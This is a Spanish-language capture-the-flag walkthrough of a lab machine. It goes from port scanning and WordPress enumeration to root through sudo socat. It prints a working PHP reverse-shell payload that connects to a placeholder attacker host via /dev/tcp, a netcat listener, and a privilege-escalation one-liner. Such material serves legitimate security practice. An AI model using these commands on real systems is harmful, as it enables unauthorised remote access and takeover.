## Fase de Reconocimiento

Comenzamos con la **fase de reconocimiento**, una etapa crítica en cualquier evaluación de seguridad o test de penetración. Durante esta fase, el objetivo principal es **recopilar información** sobre el sistema o infraestructura objetivo. Esta información puede aportar datos valiosos que nos ayuden a **identificar posibles vectores de ataque**.

---

## Escaneo de Puertos

En esta etapa, procedemos a **enumerar la máquina objetivo usando `nmap`**, con el objetivo de identificar **puertos abiertos** que potencialmente puedan servir como **puntos de entrada** al sistema.

```ruby
nmap -p- --open -Pn -n -T5 -sS <Target-IP> -vvv
```

<img src="/budahacksecurity/uploads/md_images/all/all.png" style="max-width:100%; border-radius:8px;">

---

## Puertos Abiertos Detectados

Tras completar el escaneo de puertos, se identificaron **tres puertos abiertos** en la máquina objetivo. Este hallazgo es importante, ya que cada puerto abierto representa un servicio que puede contener vulnerabilidades explotables o exponer información útil.

A continuación, procedemos a **enumerar cada puerto individualmente** con el fin de:

* **Identificar el servicio en ejecución**
* Determinar la **versión exacta**
* Buscar **configuraciones incorrectas**, **vulnerabilidades conocidas**, o **puertas traseras**
* Recopilar información que pueda guiarnos durante la **siguiente fase del ataque**

```ruby
nmap -p80,22,21 -Pn -n --min-rate 5000 -sSVC <IP> -vvv -oN Scan
```

<img src="/budahacksecurity/uploads/md_images/all/all1.png" style="max-width:100%; border-radius:8px;">

---

## Resultados de la Enumeración con Scripts de Nmap (NSE)

Al usar scripts NSE de Nmap (`-sC -sV`) durante el escaneo, obtuvimos detalles valiosos sobre los servicios que corren en los puertos abiertos.

---
🔹 Puerto 21 (FTP)

* **Servicio detectado:** FTP
* **Versión:** vsftpd 3.0.5
* **Observaciones:**
  El servidor FTP permite autenticación usando el usuario **`anonymous`**. Esto podría permitir acceso sin autenticación, convirtiéndolo en un vector de ataque prometedor que vale la pena investigar más a fondo para determinar si es posible listar, descargar, o incluso subir archivos.

---

 🔹 Puerto 22 (SSH)

* **Servicio detectado:** SSH
* **Versión:** OpenSSH 8.2p1 Ubuntu
* **Observaciones:**
  No se detectó ningún comportamiento inusual. El servicio parece estar configurado correctamente y no permite acceso sin autenticación ni expone información sensible.

---

🔹 Puerto 80 (HTTP)

* **Servicio detectado:** HTTP (servidor web)
* **Versión:** Apache 2.4.41
* **Observaciones:**
  No se observó comportamiento anómalo durante la inspección inicial. La página principal responde correctamente. Se recomienda un escaneo más profundo usando herramientas como `gobuster` o `nikto` para identificar rutas ocultas, archivos sensibles, o vulnerabilidades web.

---

## Enumeración del Puerto 21 (FTP)

Tras confirmar que el puerto **21** está abierto y corriendo un servicio **FTP**, intentamos conectarnos usando el usuario **`anonymous`**, ya que el servidor permite acceso sin autenticación.

```ruby
ftp <ip>
```

La conexión fue exitosa. Sin embargo, tras listar el contenido del servidor FTP usando `ls`, observamos que:

* **El directorio está vacío**
* **No hay archivos ni carpetas visibles**
* **No hay permisos de escritura disponibles**

<img src="/budahacksecurity/uploads/md_images/all/all2.png" style="max-width:100%; border-radius:8px;">

---

## Enumeración del Puerto 80 (HTTP)

Al acceder a la IP objetivo mediante un navegador en el **puerto 80**, se carga la **página por defecto de Apache**.

<img src="/budahacksecurity/uploads/md_images/all/all3.png" style="max-width:100%; border-radius:8px;">

---

 Fuzzing Web en el Puerto 80 (HTTP)

Dado que se muestra la página por defecto de Apache y no hay un sitio web ni rutas visibles, decidimos realizar **fuzzing web** para descubrir directorios o archivos ocultos en el servidor.

Para esta tarea, usamos **`ffuf` (Fuzz Faster U Fool)**, una herramienta rápida y eficiente para fuerza bruta de rutas web.

```ruby
ffuf -ic -c -w /usr/share/wordlists/dirbuster/directory-list-2-3-lower-case-medium.txt:FUZZ -u http://10.10.219.250/FUZZ -mc 301,200
```

<img src="/budahacksecurity/uploads/md_images/all/all4.png" style="max-width:100%; border-radius:8px;">

---

 Resultados del Fuzzing Web

Como resultado del proceso de fuzzing web, descubrimos **dos directorios ocultos** que no eran accesibles desde la página principal:

* `hackathons`
* `wordpress`

---

## Análisis del Directorio `hackathons`

Al visitar el directorio `hackathons`, encontramos el mensaje:

> **“Damn how much I hate the smell of Vinegar”**

Este mensaje parece ser una **pista**.

<img src="/budahacksecurity/uploads/md_images/all/all5.png" style="max-width:100%; border-radius:8px;">

Tras inspeccionar el código fuente de la página, encontramos **dos mensajes adicionales dejados por el creador del directorio**, uno de los cuales parecía ser una **contraseña cifrada**.

<img src="/budahacksecurity/uploads/md_images/all/all6.png" style="max-width:100%; border-radius:8px;">

Aplicando **decodificación Vigenère (Vinegar)** usando la clave **`KeepGoing`**, logramos recuperar el texto plano original.

Esto confirma que:

* **`KeepGoing` es la clave de descifrado correcta**

<img src="/budahacksecurity/uploads/md_images/all/all7.png" style="max-width:100%; border-radius:8px;">

---

## Enumeración de WordPress

Navegar al directorio `/wordpress` confirmó que la aplicación está corriendo **WordPress**.

Para continuar la enumeración, usamos **WPScan**, una herramienta diseñada específicamente para identificar usuarios, plugins, temas, y vulnerabilidades conocidas en instalaciones de WordPress.

Objetivos de la Enumeración con WPScan

* Identificar usuarios registrados (para ataques de fuerza bruta o ingeniería social)
* Detectar plugins vulnerables
* Identificar la versión de WordPress para investigar exploits

<img src="/budahacksecurity/uploads/md_images/all/all9.png" style="max-width:100%; border-radius:8px;">

```ruby
wpscan --url http://<IP>/wordpress --enumerate u,p
```

<img src="/budahacksecurity/uploads/md_images/all/all10.png" style="max-width:100%; border-radius:8px;">

Identificamos un **plugin vulnerable a LFI (Local File Inclusion)** y también descubrimos un nombre de usuario válido de WordPress: **`elyana`**. Esto nos proporciona un punto de apoyo sólido para la explotación.

---

## 2. Explotación mediante Subida de Reverse Shell

Con un **usuario (`elyana`)** y **contraseña** válidos, procedemos a iniciar sesión en el **panel de administración de WordPress**:

<img src="/budahacksecurity/uploads/md_images/all/all11.png" style="max-width:100%; border-radius:8px;">

Una vez dentro:

1. Navegar a **Appearance → Themes**
2. Seleccionar un tema activo (por ejemplo, *Twenty Twenty-One*)
3. Abrir el **Theme File Editor**
4. Elegir un archivo PHP que se ejecute al visitar el sitio (por ejemplo, `404.php`, `footer.php`, `functions.php`)
5. Pegar una reverse shell en PHP, como esta:

```ruby
<?php
exec("/bin/bash -c 'bash -i >& /dev/tcp/YOUR_IP/PORT 0>&1'");
?>
```

En la máquina atacante:

```ruby
nc -lvnp <port>
```

<img src="/budahacksecurity/uploads/md_images/all/all12.png" style="max-width:100%; border-radius:8px;">

---

## Estabilización de la Shell

Una vez obtenida la reverse shell, la actualizamos a una shell totalmente interactiva:

```ruby
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

```ruby
export TERM=xterm
```

Suspendemos la shell con `Ctrl + Z`, luego en la máquina atacante:

```ruby
stty raw -echo
fg
```

Ahora tenemos una **shell totalmente interactiva**.

---

## 3. Post-Explotación

Tras obtener el acceso inicial, comenzamos la **fase de post-explotación**, enfocándonos en la **enumeración del sistema** y la **escalada de privilegios**.

Dentro de `/home/elyana/`, encontramos un mensaje que indica que **la contraseña del usuario está oculta en algún lugar del sistema**.

<img src="/budahacksecurity/uploads/md_images/all/all13.png" style="max-width:100%; border-radius:8px;">

Buscamos archivos propiedad de `elyana`:

```ruby
find / -user elyana -type f 2>/dev/null
```

<img src="/budahacksecurity/uploads/md_images/all/all14.png" style="max-width:100%; border-radius:8px;">

Cambiamos al usuario:

```ruby
su elyana
password --> E@syR18ght
```

Tras iniciar sesión, obtenemos la primera flag y revisamos los permisos de sudo:

<img src="/budahacksecurity/uploads/md_images/all/all15.png" style="max-width:100%; border-radius:8px;">

---

## Escalada de Privilegios Usando `socat`

Durante la enumeración, descubrimos que **`/usr/bin/socat`** está disponible y puede ejecutarse con **privilegios de sudo sin contraseña**.

Usando **GTFOBins**, identificamos una técnica confiable de escalada de privilegios:

```ruby
sudo socat stdin exec:/bin/sh
```

<img src="/budahacksecurity/uploads/md_images/all/all16.png" style="max-width:100%; border-radius:8px;">

---

## Conclusión

Logramos obtener con éxito **acceso root**, completando todas las fases del ciclo de vida del ataque: descubrimiento de vulnerabilidades, explotación, post-explotación, y escalada de privilegios.

Aunque esta máquina puede parecer **fácil** en un primer momento, sirve como una excelente plataforma para practicar técnicas esenciales de hacking ético como:

* Detección de vulnerabilidades LFI
* Análisis de usuarios y permisos
* Escalada de privilegios usando **GTFOBins**
* Manejo y estabilización de reverse shells

> Este tipo de retos nos prepara para escenarios del mundo real, donde el éxito depende de la observación, la persistencia y la creatividad.
